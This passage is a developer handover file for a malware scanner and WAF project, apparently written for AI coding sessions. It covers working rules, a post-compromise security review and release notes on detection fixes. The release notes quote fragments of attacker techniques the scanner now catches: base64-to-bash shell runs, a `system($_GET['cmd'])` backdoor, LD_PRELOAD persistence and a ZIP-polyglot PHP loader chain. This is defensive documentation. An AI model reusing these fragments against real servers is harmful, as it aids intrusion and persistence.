# xPGuard: handover for a new session

Read this first in any new chat or Claude Code session that continues the
project. It holds the rules, the current state and what is still open.

## Project

- **xPGuard**: malware scanner, WAF, firewall and IPDB for cPanel/LiteSpeed
  hosting servers. A Go agent runs on each server; the portal at
  `app.xpguard.org` manages the fleet; the sales website is `xpguard.org`.
- Repository: `xmarthost/xmartguard`.
  - `agent/`: Go agent, with packages scanner, waf, firewall, ai, settings,
    notify and store.
  - `server/`: portal API (TypeScript, Postgres, vitest). Its MCP connector
    is `server/src/routes/mcp.ts`.
  - `web/`: portal UI (React, Tailwind).
  - `deploy/`: setup script.
  - `docs/`: notes. See `PROJECT-REPORT.md`, `WAF-RULESETS.md`,
    `TESTING.md` and `AI-TRAINING.md`.
- Current release: **0.24.98** (see `VERSION`).

## Working rules

- **Every fix is for the whole fleet and for future servers (owner's
  standing rule, pinned).** A false positive or a wrong block found on one
  server is fixed in the engine (scanner, WAF or firewall logic), never
  only by restoring, allow-listing a hash or excluding one site. Restoring
  a file only repairs that copy; the release must make every server,
  including new ones and fresh scans, judge that *kind* of file correctly,
  while the malware next to it is still caught. Each fix gets a regression
  test with an inert fixture of the case (scanner: `fleetfp_test.go`,
  `families_test.go`, `binary_test.go`; WAF: the Apache tests), and the
  report to the owner says what changed in the engine, not only what was
  restored.
- **No avoidable web server restarts (owner's standing rule,
  2026-11-07).** LiteSpeed restarts all its server processes on every WAF
  reload; open HTTP/2 and HTTP/3 connections drop (customers saw
  ERR_CONNECTION_CLOSED and ERR_QUIC_PROTOCOL_ERROR when business500
  restarted about every 20 minutes for CAPTCHA passes). Check every update
  for it: no reload per visitor, per pass, per withdrawal or on a short
  timer. Change or add WAF rules only when it is really needed (one reload
  for a release or a real rule change is fine). Prefer ipset, cookies or
  anything read at request time over lists that need a reload. Current
  reload sources and their limits are listed under 0.24.41.
- **Language**: reply to the owner in Roman Urdu.
- **Branch**: work on the session's branch (0.23.5:
  `claude/keen-wozniak-eebt73`, 0.23.6 to 0.24.20 too), then push to `main`:
  ```
  git push -q -u origin <branch> && git fetch -q origin main && git merge-base --is-ancestor origin/main HEAD && git push -q origin HEAD:main
  ```
- **Releases**: bump `VERSION`, run the tests, commit as
  `Release x.y.z: …`, push. Then give the owner the update command:
  ```
  curl -fsSL https://raw.githubusercontent.com/xmarthost/xmartguard/main/deploy/setup-almalinux.sh -o /root/setup.sh && bash /root/setup.sh --domain app.xpguard.org --email support@xmarthost.com --billing-site https://xpguard.org
  ```
  Rollback is the same command with `--branch backup-<version>` (for
  0.24.20: `--branch backup-0.24.19`; see "Rollback" under 0.24.20 below);
  agents never downgrade on their own (0.23.0), so they are put back by
  hand.
- **Commits**: no AI model names in commits or code. End each commit with
  the session's `Co-Authored-By` / `Claude-Session` trailer.
- **Tests**:
  - Agent: `cd agent && go test ./...`. The WAF tests use real Apache;
    stop and start it cleanly between runs.
  - Server: start Postgres first (`service postgresql start`), then
    `npx vitest run --maxWorkers=4`.
  - Web: `npm run build`. Do not run prettier on web files: it reformats
    whole files.
- **Screenshots**: run Playwright with
  `NODE_PATH=/opt/node22/lib/node_modules`. Reset the test admin with
  `npx tsx src/cli.ts set-password admin@xmartguard.com admin-password-123`.
  No real hostnames in screenshots.

## Hard limits (never break these)

- The project is educational and non-commercial.
- **cPGuard**: never copy its code, signatures, rules or IPDB. Never commit
  cPGuard files. No cPGuard or Imunify branding. Don't decode ionCube.
- **Malware.Expert**: never copy its rules or bypass its anti-scraping.
  Never commit the Malware.Expert serial key (the owner has it; it is not
  in this repo).
- **Keys**: never commit or put in tests the Spamhaus DQS key, the
  AbuseIPDB key or the Turnstile secret.
- **Quarantine samples**: the 200 samples in `/home/bench` stay local and
  are never committed. Tests use harmless fixtures.
- **Content**: never print malware or write exploit payloads. The WAF is
  defensive only.
- **Customers**: they must never see master settings. Security must not get
  in real visitors' way.
- **No automatic learning on servers**: only decisions an admin approved
  reach servers. Auto-exclusions only suggest. New WAF rules start in watch
  mode until approved in Learning Center » Rule approvals.
- **WHMCS**: a WHMCS module (feature 18) is not wanted; customers buy on
  the website.

## Security review after the cPGuard compromise (2026-11-03/04), owner decisions pending

cPGuard's own portal was compromised (2026-11-02 ~02:08-03:20 UTC: billing app
first, then the portal pushed the attacker's code to agents as root). A
second session checked xPGuard against the same path. No code changed; its
HANDOFF commit (f8f61e8) was never pushed (GitHub 403), so it is written here.

Fleet check (connector, 30 days): the attack addresses 94.183.188.91,
5.182.208.167, 5.182.208.206 appear in no WAF or firewall event on any of
the 17 servers, portal server business900 included. Not a full proof: the
WAF logs only blocked or watched requests. 5.182.208.x is the provider of
business400 (5.182.209.115); nothing there either. Open question for the
owner: was cPGuard installed on any of our servers during that window? If
so: change root password, SSH keys and MySQL root password there, and check
`/var/tmp/.cpg91511_sh`, `/etc/cron.d/i93677`, `/var/tmp/.i93677/`.

Weak points on the same attack path:
1. Critical: agent updates trust the portal alone. The updater downloads the
   binary and checks the sha256 the same portal gives; no offline signing
   key. A hacked portal can run its own agent as root on every server.
   `portal.move` can also send agents to another portal.
2. Critical: the portal (app.xpguard.org) and the billing site (xpguard.org)
   run on business900, a shared cPanel server with ~590 customer sites. A
   local root from any site there gives the portal and then the fleet.
   Advice: move portal and billing to a small VPS of their own.
3. High: the portal is built with `curl .../main/setup.sh | bash` from
   GitHub main. A taken GitHub account gives the portal. Advice: 2FA,
   branch protection on main, review of Actions secrets.
4. Medium: the MCP connector token can run actions on every server
   (delete, firewall, settings). Advice: expiry and an IP restriction.
5. Medium: two fake customer accounts together can list an address in the
   IPDB (one alone cannot; trusted services are never listed). Advice: weigh
   account age or a paid plan.
6. Low: keep a full log of admin and billing requests on the portal, so an
   attack's request can be found afterwards (still to check).
Already strong: agent messages are signed (Ed25519 per server); a
customer's AI knowledge stays in that account; learned names need the
owner's approval before the fleet uses them; agents refuse WAF rules with
`exec:`, `proxy:` and `setenv:` (a portal rule cannot run code); updates
only over https with certificate checks, never a downgrade.

Release signing plan (waiting for the owner): an Ed25519 key that is never
on the portal; every agent binary signed; the public key built into the
agent, which refuses an update without a valid signature whatever the
portal says. Two ways explained to the owner: (1) the private key as the
GitHub Actions secret `XPGUARD_SIGNING_KEY`, CI signs each release (advised;
needs 2FA on GitHub); (2) the key on the owner's PC or USB, a one-line
signature pasted into the portal per release. The owner generates the key
with a command we give (the key never goes through a chat); only the
public key is shared. The first release with the check is the last one
accepted unsigned. A lost key: agents keep running but take no update until
reinstalled with a new key, so keep a backup of the private key.
Also asked: add cPGuard's public IOCs (file paths, hashes) to the scanner?
They are threat intelligence, not cPGuard code or signatures, but the hard
limit says nothing of cPGuard, so the owner decides.

## Full-scan review, part 1 (2026-11-01): 7 finished servers, not released

The owner's full scans (started 2026-10-31 ~21:48 UTC) finished on
business200.websoulhost, server100, business200.mypowerful, business900,
business400, business700 and cloud2 (3,100 findings; business700 and
cloud2 none). Each signature family was reviewed: AI-clean ones by their
content (67 representative files read), the rest by place and family.
The owner said: no release and no stopping scans until all servers are
reviewed; one release at the end.

Restored as false positives (action restore, 445 files): softpanel
add_*.php on ~40 business900 accounts, PHPMailer examples, PayPal Payments
modules, Codestar helpers (codestar-framework, carriar/plumco/cascara/
ukrdevs cores, claue, codevz-plus), RealHomes admin tabs, seraphinite
common.php, penci-feeds, thim-core, gt3 wbc_importer, sb infinite scroll,
PhpSpreadsheet, phpBB captcha, vendor tests (keccak, bitwasp, swiftmailer,
geo-io, Symfony fixtures, php_codesniffer), Dolibarr, aMember License and
new-rewrite, ManageWP worker (gdcorp), PxPSmarty, Duplicator installer
copy, getID3 demo, Swift Performance cache, WCUF, OJS backup, log-viewer,
EMCP malware audit, ui2pdf, WooCommerce/Elementor/Redux `.temp.<ns>.`
copies, the techicon contact forms and rightmovedispatcher contact page.
Two failed: the site already had a new copy (signsbradford seraphinite,
vipflare ImageCreate).

Correct detections where the AI said clean (left quarantined): the
PHPLock .htaccess family (the "suspected" extension list and shell names
in the allow list), the alhafeezenterpri hello-elementor *.zip
(orbit-patcher-ultra), the fake plugins yeost-seo (KodBox file manager),
analytics_<ts>/lndex.php (credential harvester), cdn-enabler-<ts> (GAwp
hidden admin), wp-lazyload-<random>-module, wpueditors (creates a user,
sends API keys out), microattribute-metacollect and wp-pup-plugin (random
word decoys), the injected nulled Porto functions.php, Mailer Pro
f/goods.php, the phishing page in .well-known/acme-challenge/cm-trash.
The casino pages of nsantosm (183, external lambercheesehub.com script)
and rktradco (78) are planted doorways.

Left for the owner (site code, not malware, but unsafe or unreadable):
upload pages that keep any file under its sent name with no login
(trust4invest and nasrentrader dicons.php, nwebsolutiontool add-blog,
gallery, app-setting, create-account, the gym uploadImageprofile.php),
propertyManagement.php (include of $_GET['tab']), xc911 (eval loader
with a fake SourceGuardian banner), the SentinelGuard licence loader of
app.waleedsubscriptions.com (eval of code decrypted with a remote key),
x-simple-ai-agent (goto-obfuscated), youchoo .user.ini (auto_prepend of
wp-config.php: check wp-config), TestEmail.php, school-management zips.

Engine fixes made (fleetfp_test.go TestFleetFullScanOwnPages, inert
fixtures, each fails on the old code; the attacker's shapes stay caught):
- PHP.Webshell.Uploader: an extension compared with fixed names counts as
  a check; a login checked in an included session/auth/login file counts
  as a login; a page that writes a record to its database (INSERT/UPDATE
  and a query call) is application code.
- PHP.Spam.Mailer: a contact form that also mails its own fixed address,
  with a subject it writes itself and no mailer-tool marks, is not a relay.
- PHP.Planted.HiddenFile: `.temp.<16-20 digits>.<name>.php` beside
  `<name>.php` is an updater's copy.
- PHP.Obfuscated.SplitFunctionName: the Codestar cs_encode_string /
  cs_decode_string helpers (every split base64 name is call_user_func's
  function, no eval and no shell call in the file).
- PHP.Loader.IncludeNonPHP: the include argument stops at the PHP block's
  end or the line (a page's include of header.php is not an include of
  the "bg.png" in its CSS).

Second round (same day): samples of every group the AI called malicious
or suspicious or did not judge (110 files read, 1-3 per signature, other
accounts each): 101 correct, 6 false, 3 unsure. Every large group held
(Htaccess.PHPLock 1325, Webshell.Uploader 167, ClickFix 158, worksec.php
148, the .sc_ campaign zips and loaders, ~/.cache/.<sha1> daemons, which
are malware: a process keeps them coming back, kill it). False:
metasynctech theme tools/*.php (4, WPAdminLogin; restored), the
nwebsolutiontool admin pages (left for the owner, unsafe uploads), a
6-byte "<?php" hidden file, the Installatron worker it-api.php
(zetasolve; a migration leftover, safe to delete). More engine fixes:
- PHP.Backdoor.WPAdminLogin: not a file that exits unless PHP_SAPI is
  "cli" (a developer's command-line tool cannot be reached from the web).
- inertPHP: "<?php" with nothing after it runs nothing.
For the owner: hidden admins made by the backdoors must be removed from
the databases (wp_update: nsantosm, moomalsa, isoqar; admindefault:
nsantosm; root: uqpblrxn); infected genuine files need a clean copy
(woodmart vc-functions.php, hello-elementor elementor-functions.php,
Elementor placeholder-image.php, wp-includes class-wp-widget-recent-
comments.php of uqpblrxn); rktradco's casino posts are in its database;
webdesynix's .sc_ loader names paths of innov8webs (check account
isolation on business200.websoulhost); xmartgd keeps cPGuard's quarantine
inside public_html (the scanner reads it: decide whether other products'
quarantine folders are skipped).

Plan for the next fixes (same review of the 10 servers still scanning,
then one release with all fixes):
1. Encoded data that never runs (PHP.Suspicious.EncodedPayload: test
   vectors, PayPal Apple Pay hex, phpBB glyphs, settings blobs, licence
   nags): count base64/hex only when it reaches eval, include, a dynamic
   call or a file write.
2. PHP.Obfuscated.PackedOneLiner on generated settings arrays (PayPal
   Payments services.php/extensions.php).
3. PHP.Backdoor.FileDropper and PHP.Uploader.MoveUploadedFile in vendor
   and site code (Duplicator, WCUF, Swift cache, aMember, AltumCode,
   session-gated admin pages): small body, request-named path, no login
   and no type check is the dropper; the rest is not.
4. PHP.Backdoor.CommandInjection only with request data reaching the
   shell unescaped (log-viewer hostname -I, ffmpeg with escapeshellarg).
5. Rule words inside security plugins (emcp-tools, search-nulled scanner).
6. PHP.Backdoor.DynamicCall on `new $class` widget factories (thim-core,
   ACF Extended); PHP.SEO.Cloaking on cache plugins (seraphinite);
   PHP.WebShell.FunctionBypass on penci-feeds (ini_set safe_mode only).
7. Disguised.MarkupInImage on an HTTrack meta-refresh stub saved as .jpg.
8. The split base64 name of the seoaal theme ($f($read_more_text), output
   only).
9. Installatron worker (signed commands) and other products' quarantine
   folders.
10. vps900 essentia full scan stuck (1,360 files in 18 hours) and
   business500 slow on the "nobody" unit: scanner stall to find.

## Open for Monday (2026-11-02), after the owner's full scans

Review of the last 12 hours of findings (2026-10-31, 05:30-17:30 UTC, all
17 servers on 0.24.20). Scanner false positives to fix in the engine
(with fleetfp_test.go fixtures), not by restoring:
- **Empty-file hash as malicious**: findings `XG.AI.Malicious` with sha256
  e3b0c442…b855 (the empty file) and size 0 (business700: topspeed
  scripts/fvf.php and update_slider.php, clickcre xstore
  parse-video/index.html), all with the reason "Obfuscated backdoor in
  mu-plugins". The same hash with reason on business400 flightap
  dash/al.php (size 456421: hashed while being written). The AI verdict
  store holds the empty hash as malicious: never ask about, store or apply
  a verdict for an empty file or the empty hash.
- **Admin panel upload scripts as PHP.Webshell.Uploader** (AI clean 100,
  left quarantined): braznsurgical `__agileadmin/product_*.php`,
  `gallery.php`, `catalogue_edit.php` (business100), bashspowear
  `bwadmin/product_add.php`, hastycointernati and harrod
  `softpanel/add_*.php` (business900). Custom admin CRUD pages with an
  upload form.
- **Libraries**: PhpSpreadsheet `Shared/Xlsx/AgileEncryption.php`
  (PHP.Suspicious.EncodedPayload, business900 qhub), penci-feeds
  `bootstrap.php` (PHP.WebShell.FunctionBypass, business200, two sites,
  same hash), EWWW Image Optimizer `binaries/pngquant-linux`
  (Binary.ELF.InWordPressContent, s1 bcconservative, in wp-content/upgrade).
- topspeed `scripts/functions.php` (PHP.Suspicious.RawUploadName, AI clean)
  quarantined, restored and quarantined again within minutes: check the
  loop.
- Correct quarantines with a wrong AI "clean": Tiny File Manager as
  `wp-content/log.php` and `wp-admin/includes/log.php` (business600
  globalon), the dropper `plugin.zip` (business100 jamiaqadria).
Active reinfections (the site keeps writing new copies; the owner/customer
must clean the entry point): business200.websoulhost alhafeezenterpri
(e315e231.zip / d4bb8bf4.zip every few minutes), business300 eurythmi
(crux-archiver-vox.php, ~15 copies) and biochemi, s5 yoursitebytech
(drift-extension-jet, 41a3e1ef.zip), server1 biggerbr (vivid-enhancer-vox
in plugins and mu-plugins, three sites), business600 activat2
(traitement.php card phishing, 4 copies), business200 safarmu1 (bd-*
plugins, byte-guard-plus).
WAF: next is the plan's own direct-deny rules (phase 2) from fleet logs.

## How things work (recent, easy to get wrong)

- **A blocked person always gets the CAPTCHA, never a silent timeout
  (owner, 2026-11-18: "hum past mein bhi ye issue kafi bar discuss kr chuke
  hai").** Customers on IPDB-listed or banned addresses kept reporting
  cPanel / sites that "can't be reached" (0.24.41 left "cPanel :2083
  aborts" unexplained; business500 89.211.224.34 on 2026-11-18). Root
  cause: only 80/443 were redirected to the CAPTCHA, every other port of a
  listed address was dropped. Rule from now on: every port a person opens
  in a browser (websites 80/443, cPanel 2082/2083, WHM 2086/2087, webmail
  2095/2096; `firewall.CaptchaHTTPPorts` / `CaptchaHTTPSPorts`) goes to the
  check, and a pass lets the address past the IPDB on every port. When a
  new browser-facing port appears (a panel, a custom admin port), add it
  there with a test; never answer such a report by whitelisting the
  address alone.
- **WAF direction agreed with the owner (2026-10-31).** Free rules only:
  OWASP CRS stays (the only free, regularly updated set; Imunify360's WAF
  needs its paid licence, ImunifyAV has no WAF, coraza-coreruleset is the
  same CRS packaged for the Coraza engine). Three layers: (1) xPGuard's
  own rules, direct deny in phase 2 with no score, written in the style of
  Malware.Expert's (ideas only, nothing copied) and only with variables
  and operators that work on Apache and LiteSpeed alike; (2) the CRS,
  unmodified, from the official release; (3) exclusions (CRS plugins,
  ours). When the owner reports a new CRS release: read its changelog,
  run the Apache sweep, check a LiteSpeed server's engine report, then
  set the version in the portal. LiteSpeed's own documentation
  (docs.litespeedtech.com/lsws/cp/cpanel/mod_security/, pasted by the
  owner; the session's network blocks that host) says it is "not
  possible to be 100% compatible with Apache", that XML parsing, Lua and
  PDF functions are not supported, that static files skip ModSecurity,
  that only Serial audit logs exist, and that its "Rule not supported"
  errors "can simply be ignored". If an article cannot be fetched, stop
  and ask the owner to paste it.
- **Health check script fixes (2026-11-08, no agent release).** First runs
  on business300/500/800: a restart LiteSpeed logs twice in one second is
  counted once; a note that before agent 0.24.46 xPGuard's reloads were not
  logged (they show as "cPanel or other" for older times: business500's
  19:26:50 and 20:13:47 were xPGuard's pass-list reloads); 509 (account
  bandwidth used up) is listed with 503/508 (ennovizion.com 24,842 and
  btkrate.com 16,110 × 509, mostly to Googlebot); lveinfo as a table (the
  JSON parse printed nothing); WAF self-test and monitor events parse the
  indented JSON of `xpguard-agent call`. LSAPI max-children lines mostly
  do not name the account.
- **Release 0.24.98: PHP in temporary files under any name** (2026-12-04,
  business100 while the owner tried Imunify360 there; xPGuard was
  uninstalled from it for the trial). Imunify360's Proactive Defense showed
  sites (zeeittechnology.com, grandsphereexports.com) running PHP from
  /tmp/temp_<hash>.temp: a dropper writes the code it received there and
  includes it. ".temp" is not a script extension, so the scanner never read
  such a file. A file in /tmp, /var/tmp, /dev/shm or an account's ~/tmp
  that starts with a PHP tag is now judged as PHP (`tmpScriptPath`,
  `startsLikePHP`); other files there are still not read. Test:
  TestFleetPHPInTempFile. Also seen there, not changed without a sample:
  /home2/dcrafthu/public_html/wp-includes/header.php (no such core file;
  Imunify360 knew its hash) and PHP run from a .txt in brandavi's
  Shopyworld plugin (aqogakoga/tojezhu.txt). The owner compared
  Imunify360's features with xPGuard's; its registration failed ("Licenses
  limit exceeded"), and the load stayed the same with xPGuard off.
- **Release 0.24.97: a path scan someone waits on does not crawl**
  (2026-12-04, business100). The owner's path scan of /home2/thespark ran at
  ~20 files a second (35,800 files in 30 minutes; the server's full scans
  do ~150): scans run at the lowest CPU and disk priority, "auto" starts one
  thread and adds more only from free CPU, and every file waits up to a
  minute while the load per CPU is above 1.0; business100 (MariaDB 270%+,
  load 25-40 on 16 cores) is always above it. A path scan (kind "path", one
  folder an administrator or the account's owner started) now runs with
  `SpeedManual`: the fast thread count (half the CPUs, at most 32) and no
  load pauses, still at the lowest priority, so the kernel gives the sites
  the CPU first. New-site scans stay "low"; scheduled scans keep their
  speed and pauses. Not a setting (settings still take auto/low/fast).
  Test: TestManualScanDoesNotPause.
- **Release 0.24.96: a compromised cPanel account's kit** (2026-12-04,
  business100; accounts thespark, alaikabl, ajokaorg, gunsacce, otctdnwa,
  tecnsolu; evidence zip from the owner, checked against the scanner: 2 of
  65 files caught before, every malicious one after). The agent had
  disabled the miner's crontab line and alerted on the miners, but:
  (1) shell startup files were never read (no extension, no script start):
  `shellStartup` judges ~/.bashrc, .bash_profile, .profile, .zshrc and
  ~/.ssh/rc: an encoded command run (`echo <b64>|base64 -d|bash`,
  `eval "$(echo '<b64>' | base64 -d | gunzip)"`) is
  Shell.Persistence.EncodedCommand, an account library preloaded
  (LD_PRELOAD=~/.local/lib/libglib-2.0.so.0) LibraryPreload, `exec -a '['`
  KernelThreadName, a blob in ~/.ssh/rc SSHRC; the hint sweep looks at
  these files. (2) Miners "[mm_percpu_wq]" and "[kstrp]" were recognised
  but only alerted on for days: processes.kill was off. A Malicious process
  is now killed whatever the setting (the setting decides for suspicious
  ones). An account's program named like a system service anywhere in the
  home (gsocket as ~/.ssh/authorized_key/sshd, installed again on thespark
  on 2026-12-04 after the cleanup, only alerted on) is Malicious, and its
  file Binary.ELF.FakeSystemService. A program in ~/.config (the miner
  ~/.config/htop/defunct, stripped, config in defunct.dat) is
  Binary.ELF.InAccountConfig. (3) Web shells: PHP.Obfuscated.ChunkedBase64Eval
  (200+ `$z .= "xxxx";` pieces, base64 twice, eval; 557-590 KB),
  PHP.Backdoor.RemoteTempInclude (URL from single-character arrays, curl,
  tmpfile() include), PHP.Webshell.WebConsole (nickola's Web Console),
  PHP.Webshell.FileManager (paths swapped from ["/","\\",".",":"]).
  (4) Gambling doorways: a folder index of a WordPress site with a slot
  title and slot words all over it, or numbered brands (KL108 Slot88,
  SUNDA787; \bslot\b missed "Slot88"): HTML.SEOSpam.GamblingDoorway; the
  generator (list.txt, path.txt, template.php) PHP.SEOSpam.DoorwayGenerator
  and its template (`<?php echo $BRANDS ?>`) DoorwayTemplate.
  DetectionVersion 2026-12-04. Tests: TestFleetCompromisedAccountKit (inert
  fixtures and clean startup files, a booking page, a casino site of its
  own), TestMaliciousKilledWithKillingOff (a real "[xg_test_wq]" process,
  fails without the fix), TestAssessLevels. Not changed: ~/.trash is still
  skipped (cPanel's deleted files, not served).
- **Release 0.24.95: ZIP polyglot loader** (2026-12-03, superfast,
  bookbymarye.com `legal-notice/uploads/icons/v1/src/mel/oluf/admin.php`,
  24 KB, sent by the owner; missed by every scan and by the path scan of
  0.24.94's review). The file is a ZIP archive: its first entry, stored
  uncompressed, holds PHP behind comment noise and mixed-case names
  (`ob_enD_clEAN().exiT(InclUDe_onCE(~RawURldECODE(...).__FiLE__."/"...))`)
  that includes the file itself as
  `php://filter/string.rot13|convert.base64-decode|zlib.inflate/resource=phar://<file>/<entry 2>`;
  the second entry is the shell (another obfuscated eval) compressed and
  encoded, out of reach of text rules. New `zipPolyglot` (analyze.go, first
  check): a file PHP runs (.php*, not .phar/.phps; .phtml, .pht, .inc) that
  starts with a ZIP header and holds a PHP tag is PHP.Loader.ZipPolyglot
  (virus) when it includes itself (include/require and __FILE__), otherwise
  PHP.Suspicious.ZipAsPHP. No genuine .php starts with a ZIP header.
  DetectionVersion 2026-12-03 (the hint sweep re-checks admin.php and
  uploads/ copies at once). Test: TestFleetZipPolyglotLoader (inert
  fixture; .phar, .zip and a PHP file mentioning the header stay clean).
  The upload approver (0.24.94) blocks it too.
- **Release 0.24.94: upload scanner judged nothing; login passwords kept
  out of the audit log** (2026-12-03, four DeepSeek audits: business800,
  business500, superfast, business100; each claim checked against the code
  and the servers). (1) `scan-upload` (the WAF upload approver, rule
  7700101) answered "1 xPGuard: clean" for every file: the web server's
  temporary copy can belong to root, and root's files are skipped as the
  system's (ScanRootFiles), so even `system($_GET['cmd'])` and the agent's
  own quarantined malware passed. Reproduced here (root-owned: clean;
  the same file owned by nobody: PHP.Backdoor.CommandInjection).
  `scanner.UploadVerdict` judges an upload by content whoever owns it
  (Scanner.ignoreOwner); scans still leave root's files. Test:
  TestUploadVerdictIgnoresOwner. (2) The login counting rules (7700401-7700407,
  the WooCommerce checkout count, the CAPTCHA pass-cookie rules) were
  "pass,log": ModSecurity then writes the transaction to its audit log, and
  cPanel's audit parts include the request body, so XML-RPC and wp-login.php
  passwords sat there in plain text (business800). They are now
  "pass,log,noauditlog" (CRS 4.30 uses noauditlog too, so LiteSpeed takes
  it): the error log line the agent counts stays. Test:
  TestLoginRulesKeepPasswordsOutOfAuditLog. Checked and not changed:
  business100's agent is at 3.7% CPU after 0.24.93 (was 160%; the
  "log reader" blamed is 0.1-0.2% in every profile); superfast runs
  fanotify on the whole filesystem (`realtime_whole_filesystem: true`), and
  the auditor's "new folder not watched" test files were written as root,
  which the scanner skips by design; the ClamAV-format signatures are loaded
  (50-58 MB in every profile; the auditor looked in an empty folder);
  "@ipMatchFromFile per request" (ModSecurity reads the files when the
  rules load); "Hash is full" was 2026-11-10 and fixed then
  (capTempBans); CMS updates for sites whose database is down are already
  skipped; WAF events are kept 35 days (SQLite reuses the free pages; no
  VACUUM on a live 3 GB database); real AI crawlers are allowed by design.
  Open: bookbymarye.com's `legal-notice/uploads/icons/v1/src/mel/oluf/admin.php`
  (superfast, 24 KB) is not detected by a path scan: the owner is asked for
  the file to build a signature.
- **Release 0.24.93: flood bans hold in a whitelisted country; the
  CAPTCHA ports are rate-limited per address** (2026-12-03, business100
  after 0.24.92). The detector had banned ~950 flood addresses, but (1) the
  agent used 1.6 cores: the profile showed TLS handshakes (crypto bigmod,
  5,679 goroutines) in the CAPTCHA server, not the log reader (0.2%):
  banned addresses are redirected to the CAPTCHA ports, whose ACCEPT came
  before the DoS limit, and the bots reconnected at once after every
  answer. New connections to the CAPTCHA ports (also redirected ones) are
  now limited to 12 a minute per address, burst 15 (`CaptchaConnPerMinute`,
  `CaptchaConnBurst`; nft set `captcha4/6`, iptables hashlimit `xgcap`,
  counter `xg-captcha`); a person needs a handful. (2) The flood's
  Pakistani addresses (~100 requests a second each) were never banned:
  Pakistan is whitelisted (ignored_countries), and the whitelist is part of
  the exempt set checked before every ban. `AutoBanFlood` bans a flooding
  address also in a whitelisted country, and the kernel now checks a
  temporary ban (and its CAPTCHA redirect) before the exempt set, in both
  backends. Only automatic bans and an administrator fill that set; the
  ban skips ignore/allow rules, trusted services, protected addresses and
  now also CSF's allow and ignore lists (they were covered by the exempt
  set before). Other bans still skip whitelisted countries. (3) The same
  address with a query string now bans at 40 requests in 10 seconds
  (was 100; each of ~500 addresses got 100 requests through); without a
  query (a home page behind a mobile carrier's shared address) at 200.
  Tests: TestFloodBanHoldsInWhitelistedCountry (kernel, both backends),
  TestHTTPFloodDetector (CGNAT home page case), destructive kernel tests
  pass. Not changed: real AI crawlers from their official networks are
  allowed by design (rule 7700503 blocks fake ones); WAF events are in the
  portal, not agent.log.
- **Release 0.24.92: HTTP request floods banned from the access logs**
  (2026-12-02, business100 high load). cullinanindustry.com got up to
  ~18,000 requests a second from ~500 rotating home and mobile addresses
  with old phone User-Agents, each sending one URL with a random
  cache-busting parameter (`/product/socks/?page=3&tVCwbDeYpg=Q3E5f2upcd`)
  42 times a second over one HTTP/2 connection. The DoS limit counts new
  TCP connections (SYN) only and never fired; CRS sees nothing; the
  customer's .htaccess answered 403, but LiteSpeed and splitlogs still
  spent ~2.5 cores and wrote a 35 GB log in a day. New
  `firewall/httpflood.go` (`RunHTTPFlood`, with DoS protection on) reads
  what was added to each cPanel access log (`/etc/apache2/logs/domlogs`)
  every 2 seconds and bans an address (AutoBan, source "dos", so trusted
  services, whitelists and whitelisted countries are skipped as before,
  and it is not reported to the IPDB) that asks one site for the very same
  page 100 times in 10 seconds or for 600 pages in 10 seconds (images,
  styles, scripts and fonts not counted). The kernel then drops it before
  the web server. Logs present at start are read from their end; at most
  16 MB per log per pass. Tests: TestHTTPFloodDetector, TestReadFloodLog,
  TestFloodLogHost. Not xPGuard's: the DeepSeek guard's `flood_ban4` set
  stayed empty because its cron job could not find `ipset` (PATH); the
  agent only creates and removes its own `xg_*` sets.
- **Release 0.24.91: an ending ban was recorded as a new "DoS" ban, for
  ever** (2026-12-01, s1.cobuildhost mail complaints). s1's firewall log:
  157 "DoS: more than 150 new connections per minute" bans in 4.6 hours
  from 45 addresses, each created the very second the address's previous
  ban ended (49.37.45.11: an XML-RPC ban, then a "DoS" ban every hour).
  `expire()` removed the ended ban's row; the kernel's set entry, whose
  timeout is rounded up to the second, was still there when
  `syncDoSBans()` ran right after it, so it was recorded as a fresh
  rate-limit ban for another hour, and so on. One ban for 5 failed Dovecot
  logins (an old password on a phone) kept that user's mail and websites
  out for good. `justExpired()` skips an address whose ban ended in the
  last 5 minutes; a real flood is still dropped by the kernel and recorded
  after that window. Test: TestEndedBanNotRecordedAsDoS (kernel, iptables
  and nftables; fails without the fix). Also checked for the report: the
  `!!` locked mailboxes (426) are not set by xPGuard (no shadow writes;
  OSM only holds outgoing mail through cPanel's API); xPGuard never reloads
  Dovecot (the 9 SIGHUP reloads a day are cPanel's) and rebuilds Exim only
  when its blocklist or phishing filter changes; the IPDB drop covers mail
  ports by design (a listed user passes all ports after solving the CAPTCHA
  on any site; the report found no overlap with real logins).
- **Release 0.24.90: duplicate rule id from 0.24.89** (2026-11-25). The
  portal update on business900 stopped at cPanel's `rebuildhttpdconf`:
  "Syntax error on line 16 of /etc/xpguard/waf/crs-setup.conf: ModSecurity:
  Found another rule with the same id". 0.24.89's pass-cookie rule took id
  7700048, which `IDWPUser+2` (WordPress logged-in cookie, level.go)
  already had: ids built as base+N were not in the constant list checked.
  LiteSpeed loaded both; Apache's syntax test refuses the whole
  configuration, so cPanel could not rebuild its Apache config (new
  accounts, AutoSSL) on every server. `IDSoftCookie` is now 7700075, and
  TestRuleIDsUnique renders the rules and the soft block and fails on any
  id used twice.
- **Release 0.24.89: weak-signal CAPTCHA follows the CAPTCHA mode and the
  pass cookie** (2026-11-25). superfast: 46.184.182.221 solved the check 22
  times in a day on bahrainmoverandpacker.com and quickmoversbahrain.com
  (then "ALTCHA daily limit"), and the check opened on the portal's CAPTCHA
  domain although the server is set to "website's own address". Both came
  from the CRS soft block (rule 7700905, weak signal from a clean visitor):
  its redirect was always the portal URL, and it counted a visitor as
  solved only through the pass list (`ipMatchFromFile`), which the web
  server reads after a reload, so every next page with a weak signal sent
  the visitor back. `Central.redirect()` now gives one redirect for the
  login-page gate and the soft block (CAPTCHA port via the portal, the
  site page on the website's address, the hostname page, or the portal),
  and rule 7700048 marks a visitor with a valid pass cookie (`xg_gate`,
  the same slots as the login gate) verified at once. One WAF reload with
  the release, none per pass. Test: TestSoftBlockFollowsCaptchaMode.
- **Release 0.24.88: realtime CPU, per-folder visibility, recheck of
  detected findings** (2026-11-24, deep check of all servers). business300's
  agent used ~96% CPU for about 95 realtime files/s (business200: 672
  files/s at 8%): the same large scripts written again and again were fully
  judged on every write. Realtime now remembers a clean verdict by
  path + sha256 for an hour (`rtcache.go`, at most 100,000 entries, keyed by
  the detection version and a rules generation that `SetClamDB`, the hash
  database reload and the feed reload bump), so an unchanged file costs one
  hash; any change of bytes or rules is judged in full. `agent.profile`
  now lists `realtime_hot_folders` (the folders whose files took realtime
  the most time during the profile) so a busy server can be explained.
  `findings.recheck` / `recheck_apply` also take findings left "detected"
  (never quarantined): superfast 9,290, business800 6,598 and business500
